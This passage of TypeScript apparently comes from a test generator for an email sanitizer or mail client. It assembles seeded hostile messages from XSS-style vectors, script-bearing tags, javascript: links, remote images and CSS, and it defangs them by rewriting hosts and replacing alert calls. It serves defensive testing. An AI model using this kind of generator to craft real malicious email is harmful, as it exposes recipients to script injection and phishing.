  .replace(/((?:https?|wss?|ftp):)?\/\/(?!www\.w3\.org)[a-z\d][a-z\d.-]*\.[a-z]{2,}/gi, (_, scheme?: string) => `${scheme ?? ''}//${shape.host()}`)
  .replace(/\b(?:alert|confirm|prompt)(?=\s*[(`])/g, 'console.log')
  .replaceAll('mail-fixture-script', `${canary} ${shape.id}`);
const own = vectors.map(vector => ({ source: 'corpus', html: vector.html }));
const ownHtml = own.map(vector => vector.html);

/** Message `index` of the set `seed` names. Remote images are asked for in the first `imageSlots` of every `batch`. */
export function hostileMessage(seed: number, index: number, lists: readonly ListVector[] = [], layout = { batch: 24, imageSlots: 10 }): HostileMessage {
  const rand = caseRand(seed, index);
  const id = `m${index}`;
  const shape = new Shape(rand, id);
  const known = lists.length ? lists : own;
  let family: string, html: string;
  if (index < known.length) {
    family = `list:${known[index].source}`;
    html = retarget(known[index].html, shape);
  } else {
    [family, html] = pick(rand, [
      () => ['list-mixed', retarget(pick(rand, known).html, shape) + shape.node() + retarget(pick(rand, known).html, shape)],
      () => ['list-wrapped', `${pick(rand, integration)}${retarget(pick(rand, known).html, shape)}`],
      () => ['list-in-raw', `<${pick(rand, rawTags)}>${retarget(pick(rand, known).html, shape)}</${pick(rand, rawTags)}>${shape.active()}`],
      () => ['grammar', many(rand, 8, () => shape.node())], () => ['grammar', many(rand, 8, () => shape.node())], () => ['grammar', many(rand, 8, () => shape.node())],
      () => ['mutation', many(rand, 3, () => shape.mutation())], () => ['mutation', many(rand, 3, () => shape.mutation())],
      () => ['css', `<style>${shape.sheet()}${shape.sheet()}</style><p class=x id=x title="${shape.url()}" style="${many(rand, 5, () => shape.declaration(), ';').replaceAll('"', '&quot;')}">x<a href="${shape.url()}">y</a></p>`],
      () => ['css', `<div style="${many(rand, 6, () => shape.declaration(), ';').replaceAll('"', '&quot;')}">x</div>`.repeat(1 + int(rand, 3))],
      () => ['addresses', many(rand, 6, () => `<img src="${shape.image().replaceAll('"', '&quot;')}"><a href="${(chance(rand, 0.6) ? shape.jsUrl() : shape.url()).replaceAll('"', '&quot;')}">x</a>`)],
      () => ['active', many(rand, 6, () => shape.active())],
      () => ['parity', retarget(genHtmlCase(rand, ownHtml).html, shape)],
      () => chance(rand, 0.15) ? ['heavy', shape.heavy()] : ['mutation', shape.mutation() + shape.node()],
    ] as (() => [string, string])[])();
  }
  if (index >= known.length && chance(rand, 0.4)) html = chance(rand, 0.5) ? shape.active() + html : html + shape.active();
  const text = chance(rand, 0.5) ? `${shape.active()}\n${shape.url()}` : 'Plain text';
  const verdict = pick(rand, ['none', 'none', 'none', 'none', 'none', 'spam', 'suspicious', 'phishing'] as const);
  return { id, family, html, text, subject: chance(rand, 0.5) ? shape.active() : 'Hello', ...mime(shape, html, text), ri: index % layout.batch < layout.imageSlots, verdict };
}
